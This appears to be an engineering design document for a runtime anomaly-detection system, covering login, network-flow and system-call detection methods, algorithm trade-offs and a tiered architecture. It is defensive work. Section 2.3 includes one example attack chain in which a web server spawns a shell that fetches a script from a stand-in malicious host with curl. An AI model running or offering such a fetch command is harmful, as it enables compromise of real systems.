# Runtime Anomaly Detection: Architecture, Algorithms, and Operational Trade-Offs

**Author:** Gemini Research & Security Validation Agent  
**Status:** Complete / Approved for Engineering Implementation  
**Target Module:** `backend/runtime_security/` & `ml/models/`  

---

## 1. Executive Summary

Sentinel's Runtime Security engine connects static code vulnerabilities with active runtime threats. Detecting unauthorized execution, abnormal access, and network intrusions requires a multi-tier detection architecture capable of:
1. Detecting known threat signatures via deterministic rules (low latency, high precision).
2. Detecting zero-day anomalies and behavioral drift via statistical baselining and unsupervised machine learning.
3. Modeling complex sequential and relational events (user sessions, system call sequences, lateral movement across host networks).

This research establishes Sentinel's algorithmic selection, mathematical formulations, and operational latency budgets.

---

## 2. Threat Domains and Detection Formulations

### 2.1 Authentication Anomaly Detection
Authentication anomalies represent unauthorized access attempts, compromised credentials, or account takeover (ATO).

| Attack Type | Telemetry Signatures | Detection Algorithm / Formulation | Latency Constraint |
|---|---|---|---|
| **Impossible Travel** | Sequential logins with distant GeoIP coordinates within short time windows $\Delta t$. | **Great-Circle Geovelocity Formula**: Let coordinates be $(\phi_1, \lambda_1)$ and $(\phi_2, \lambda_2)$ with timestamps $t_1, t_2$. Calculate distance $d$ via Haversine. Anomaly if: $$v = \frac{d(\text{loc}_1, \text{loc}_2)}{|t_2 - t_1|} > v_{\text{max}} \quad (v_{\text{max}} \approx 900 \text{ km/h})$$ | $< 50\text{ ms}$ (Enriched at Ingest) |
| **Credential Stuffing & Password Spraying** | High failure-to-success ratio across multiple usernames from single IP, or single username across distributed rotating proxies. | **Sliding Window Failure Entropy**: Compute Shannon entropy of attempted usernames over window $W$: $$H(U) = -\sum_{u \in U} p(u) \log_2 p(u)$$ Flag if $H(U)$ exceeds baseline threshold accompanied by failure spike ($Z_{\text{failures}} > 3.0$). | $< 500\text{ ms}$ (Redis sliding window) |
| **Session Hijacking / Token Replay** | Sudden change in Client TLS fingerprint (JA3/JA4), IP ASN, or User-Agent string during active authenticated session. | **Categorical Distance & Context Drift**: Cosine distance between session fingerprint vector $\mathbf{v}_{\text{baseline}}$ and active request $\mathbf{v}_{\text{current}}$. | $< 10\text{ ms}$ (Inline per request) |

---

### 2.2 Network-Flow Monitoring
Network-level anomalies capture Command and Control (C2) communication, data exfiltration, port scanning, and DNS tunneling.

| Threat Type | Telemetry Signatures | Mathematical & Algorithmic Approach |
|---|---|---|
| **C2 Periodic Beaconing** | Malware periodically reaching out to external IP/domain with subtle jitter added to evade simple interval timers. | **Inter-Arrival Time (IAT) Autocorrelation & Fast Fourier Transform (FFT)**: Compute autocorrelation of flow start times $\tau_i$: $$R_{xx}(k) = \sum_n x[n] x[n-k]$$ Detect dominant periodic frequency peaks in power spectral density ($S_{xx}(f)$). If peak prominence $> \theta$ and coefficient of variation $c_v = \frac{\sigma}{\mu} < 0.25$, flag as periodic beacon. |
| **DNS Tunneling / Data Exfiltration** | High volume of subdomains queried under single parent domain, large TXT/NULL record queries, high Shannon entropy. | **Character Distribution Entropy & Structural Features**: $$H(\text{subdomain}) = -\sum_{c} p(c) \log_2 p(c)$$ Compute ratio of consonants/vowels, digit percentage, and length. Classify via lightweight pre-trained Random Forest or Logistic Regression. |
| **Reconnaissance & Port Scanning** | Single source IP probing multiple destination IPs or ports with high TCP SYN / RST rates. | **Leaky Bucket & Hypothesis Testing**: Sequential Probability Ratio Test (SPRT) on connection success probability $p$: $$H_0: p = p_0 \text{ (benign)}, \quad H_1: p = p_1 \text{ (scanner)}$$ |

---

### 2.3 Host and System Call Anomaly Detection
Host monitoring captures process execution, unauthorized privilege escalation, container escapes, and suspicious memory tampering.

- **Process Lineage Trees**: Monitoring child processes spawned by long-running daemons.
  - *Normal Baseline*: `nginx` (worker) $\to$ `php-fpm` $\to$ reads file.
  - *Exploit Anomaly*: `nginx` $\to$ `/bin/sh` $\to$ `curl http://malicious.org/bot.sh`.
  - *Algorithm*: Directed Acyclic Graph (DAG) transition matrix. If edge $(P_{\text{parent}}, P_{\text{child}})$ has transition probability $P(c|p) = 0$ in the empirical baseline, trigger an immediate Critical finding.
- **eBPF System Call Sequences**:
  - Intercept system call invocations (`execve`, `openat`, `ptrace`, `setns`, `bpf`).
  - Sequence Modeling: Variable-length n-gram sliding window or sequence-to-sequence LSTM autoencoder. Flag when reconstruction loss exceeds quantile threshold:
    $$\mathcal{L}(\mathbf{x}, \mathbf{x}') = \|\mathbf{x} - f_{\text{dec}}(f_{\text{enc}}(\mathbf{x}))\|^2 > \tau_{99.9}$$

---

## 3. Algorithm Comparative Evaluation

| Algorithm Family | Model | Computational Complexity (Inference) | Memory Footprint | Interpretability | Best Suited Sentinel Domain |
|---|---|---|---|---|---|
| **Statistical Baselines** | Z-Score / EWMA / Median Absolute Deviation (MAD) | $O(1)$ constant time | $< 1\text{ MB}$ per entity | **High** (Standard deviation units) | Metric spikes (failed logins, connection counts, request rates). |
| **Tree-Based Partitioning** | **Isolation Forest (iForest)** | $O(t \cdot \log n)$ ($t=\text{trees}$, $n=\text{samples}$) | $10 - 50\text{ MB}$ | **Moderate** (Feature importance via SHAP) | Multi-dimensional tabular network flow and authentication metrics. |
| **Density-Based** | Local Outlier Factor (LOF) | $O(n \cdot d)$ (High with dataset size) | High (Requires keeping training instances) | **Moderate** | Batch offline analysis; unsuitable for online low-latency streams. |
| **Support Vector** | One-Class SVM (OC-SVM with RBF kernel) | $O(N_{sv} \cdot d)$ | Moderate ($5 - 20\text{ MB}$) | **Low** (Kernel hyperplane distance) | Bounded single-modal feature spaces (e.g. process execution parameters). |
| **Deep Neural Networks** | **Variational Autoencoder (VAE)** | $O(W \cdot L)$ ($W=\text{weights}$, $L=\text{layers}$) | $50 - 200\text{ MB}$ (ONNX / PyTorch) | **Low** (Reconstruction loss vector) | Complex system call frequency vectors and multi-modal behavioral traces. |
| **Sequence Models** | LSTM / GRU / Transformer | $O(T \cdot d^2)$ ($T=\text{timesteps}$) | $100 - 500\text{ MB}$ | **Low** (Attention weights provide hints) | Temporal system call traces, shell command sequences. |

---

## 4. Multi-Tier Operational Architecture

Sentinel avoids running expensive neural networks on high-volume raw streams ($> 100,000\text{ events/sec}$). Instead, detection is structured in three descending tiers:

```
Raw Telemetry Stream (100,000+ eps)
                 |
                 v
+-------------------------------------------------------------+
| TIER 1: Stream Filtering & Stateless Rules (Rust / eBPF)    |
|   - Latency: < 100 microseconds                             |
|   - Regex, CIDR blocklists, basic rate limiters             |
|   - Drops 90% of benign noise                               |
+-------------------------------------------------------------+
                 |
                 v
+-------------------------------------------------------------+
| TIER 2: Stateful Statistical & Isolation Forest (FastAPI/Go)|
|   - Latency: 1 - 10 milliseconds                            |
|   - Feature extraction: sliding window aggregation in Redis  |
|   - Isolation Forest scoring for multi-variable outliers    |
+-------------------------------------------------------------+
                 |
                 v
+-------------------------------------------------------------+
| TIER 3: Deep Sequence & Causal Graph Models (PyTorch Worker)|
|   - Latency: 100 ms - 2 seconds                             |
|   - Triggered only for Tier 2 anomalies                     |
|   - Evaluates process provenance DAGs, VAE reconstruction   |
|   - Correlates with static code findings (CWE / CVE)        |
+-------------------------------------------------------------+
                 |
                 v
Unified Sentinel Finding (`docs/architecture/finding-model.md`)
```

---

## 5. False Positive Management & Dynamic Baselines

1. **Warm-Up Phase**: New environments, services, or users undergo a 7-day observation period before high-severity alerts are emitted.
2. **Adaptive Quantile Thresholding**: Alert thresholds are calculated based on rolling weekly empirical quantiles rather than static thresholds, preventing alert floods during seasonal traffic spikes.
3. **Analyst Feedback Calibration**: Analyst verdicts (`resolved` vs `false_positive`) dynamically update feature exclusion weights in the active learning buffer.
